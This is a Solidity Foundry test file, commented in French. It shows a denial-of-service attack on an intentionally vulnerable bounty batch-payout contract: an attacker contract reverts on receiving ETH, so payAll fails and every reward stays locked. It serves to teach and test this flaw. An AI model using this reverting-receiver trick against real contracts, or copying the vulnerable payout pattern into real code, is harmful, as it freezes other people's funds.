
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {BountyBatchPayout} from "../../src/vulnerable/BountyBatchPayout.sol";

// Hacker malveillant : un contrat qui refuse de recevoir des ETH
contract RevertingHunterVuln {
    receive() external payable {
        revert("I refuse your ETH");
    }
}

contract DenialOfServiceVulnerableTest is Test {
    BountyBatchPayout payout;
    RevertingHunterVuln attacker;

    address company = makeAddr("company");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        payout = new BountyBatchPayout();
        attacker = new RevertingHunterVuln();

        vm.deal(company, 10 ether);
        vm.startPrank(company);
        payout.depositReward{value: 1 ether}(alice);
        payout.depositReward{value: 1 ether}(address(attacker)); // l'attaquant est dans la liste
        payout.depositReward{value: 1 ether}(bob);
        vm.stopPrank();
    }

    function test_dosBlocksAllPayments() public {
        assertEq(address(payout).balance, 3 ether);

        // payAll echoue a cause de l'attaquant
        vm.expectRevert("Payment failed");
        payout.payAll();

        // Les hackers honnetes n'ont rien recu et les fonds restent bloques
        assertEq(alice.balance, 0);
        assertEq(bob.balance, 0);
        assertEq(address(payout).balance, 3 ether);
    }
}
